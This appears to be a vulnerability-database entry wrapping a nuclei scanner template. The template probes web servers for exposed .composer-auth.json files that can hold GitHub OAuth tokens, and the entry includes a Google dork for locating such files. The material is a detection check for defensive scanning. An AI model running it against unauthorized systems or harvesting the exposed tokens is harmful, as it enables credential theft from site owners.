---
title: 'composer-auth-json: Composer-auth Json File Disclosure'
cve: ''
severity: 低危
type: ''
vendor: getcomposer
product: Composer Auth Json
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/composer-auth-json.yaml
biupoc_url: https://poc.biu.life/ti/pVA4WG9XTbNjaeNwDM0qwCHsk8wXJyMF48_Yu1_1Zl1WDa1Dr_ZcqiWFEtXE10AK1ECd8xBDgksy3_2O1-fqdnZORQ
references:
- https://s4e.io/tools/composer-auth-json-file-disclosure-scanner
- https://getcomposer.org/doc/articles/authentication-for-private-packages.md
- https://github.com/composer/composer/issues/5434
- https://stackoverflow.com/questions/66355868/where-is-composers-global-auth-json-located
- https://ploi.io/documentation/deployment/installing-a-global-authjson-for-composer
- https://github.com/dependabot/dependabot-core/issues/9115
- https://kraftner.com/en/blog/handling-authentication-with-composer-and-private-github-repositories/
- https://barrd.dev/article/install-acf-with-composer-using-auth-json-for-authentication/
- https://support.circleci.com/hc/en-us/articles/19370385371803-Managing-GitHub-Authentication-in-Composer-Based-Projects
---

# composer-auth-json: Composer-auth Json File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pVA4WG9XTbNjaeNwDM0qwCHsk8wXJyMF48_Yu1_1Zl1WDa1Dr_ZcqiWFEtXE10AK1ECd8xBDgksy3_2O1-fqdnZORQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Composer Auth Json
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Composer Auth JSON file is disclosed.

## PoC

```yaml
id: composer-auth-json

info:
  name: Composer-auth Json File Disclosure
  author: DhiyaneshDK
  severity: low
  description: Composer Auth JSON file is disclosed.
  reference:
    - https://www.exploit-db.com/ghdb/5768
  classification:
    cpe: cpe:2.3:a:getcomposer:composer:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: getcomposer
    product: composer
    google-query: intext:"index of /" ".composer-auth.json"
  tags: exposure,devops,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.composer-auth.json"
      - "{{BaseURL}}/vendor/webmozart/assert/.composer-auth.json"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'github-oauth'
          - 'github.com'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"
        negative: true

      - type: status
        status:
          - 200
# digest: 490a0046304402206310b2d9cfe2f9ec9299a9bf6683a25b3d233a08e97bed56c0f0521cabee84270220504be789e6d2c4e5d88d12212cef910d1999289b42ce1d8e750d396660e21b5b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_composer-auth-json-composer-auth-json-file-disclosure.yaml`](../../pocs/2025/2025_composer-auth-json-composer-auth-json-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/composer-auth-json.yaml
- https://s4e.io/tools/composer-auth-json-file-disclosure-scanner
- https://getcomposer.org/doc/articles/authentication-for-private-packages.md
- https://github.com/composer/composer/issues/5434
- https://stackoverflow.com/questions/66355868/where-is-composers-global-auth-json-located
- https://ploi.io/documentation/deployment/installing-a-global-authjson-for-composer
- https://github.com/dependabot/dependabot-core/issues/9115
- https://kraftner.com/en/blog/handling-authentication-with-composer-and-private-github-repositories/
- https://barrd.dev/article/install-acf-with-composer-using-auth-json-for-authentication/
- https://support.circleci.com/hc/en-us/articles/19370385371803-Managing-GitHub-Authentication-in-Composer-Based-Projects
